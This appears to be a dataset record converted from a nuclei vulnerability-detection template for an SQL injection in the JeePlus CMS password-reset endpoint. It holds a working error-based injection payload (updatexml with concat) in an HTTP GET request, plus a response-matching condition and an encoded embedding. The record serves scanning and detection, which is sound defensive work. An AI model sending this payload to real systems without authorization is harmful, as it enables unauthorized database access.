# Slot: 6edda62c0eff30d9
## Domain
security/nuclei/high

## Invariant
JeePlus CMS - SQL Injection

## Context
tags: jeeplus, jeecg, sqli, vuln
cwe: CWE-89
provenance: nuclei-templates/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/a/sys/user/resetPassword?mobile=13588888888%27and%20(updatexml(1,concat(0x7e,(select%20md5({{num}})),0x7e),1))%23']

## Gate
- dsl part=body values=['status_code == 200', "contains_all(body,'c8c605999f3d8352d7bb792cf3fdb25', 'XPATH')"] cond=and

## Embedding
3vH5Ag7vDvzm7wMHE/4R8/sK+/76BAv18Q4E7wXBFeP1++8M5wEPDREB8AUA9AEECwIbAPoXEOwFHwcJ/RPQFfMJCe/6EAMC6Rj9EfACBQX6/Qrl9Pb+CCEZCOsn9ef8/APqf/ML9QgI8PvoDgMH+AjvBPIaA/gBC/UC/RMLDR0C/f4C5g8EBhHv/vT58vfzARveA/Lz8R30C+UUBQoK+PD07DQS1fgNAfrqEOPy7/oDBg8H8BDtEfv97/kT+ury+fcG8gXsDOsbCfsP+v799gf48hcBBPIB8RENA/MX9oYX9/zp6f/9BgUGFvf7+//9/Pr2CP0K+QMKOBYT8A0EDf4O++YiBQr67vnYHAL59w4T7BsCFBP77wAIFBX/+uz09Qz4FvXaKPboAQL6+AYN6wQYCPwqDwQo9/X29PMo+6QCBAjz8A3r4fD+FPAcEAoM9Qj5/Ac0M/4M/RAJH+UIERAeCv4IAP/qHff2C+f98Bn8Cf3w8BH6CvcDAvr1CAPs

## Metadata
- source: marked
- severity: high
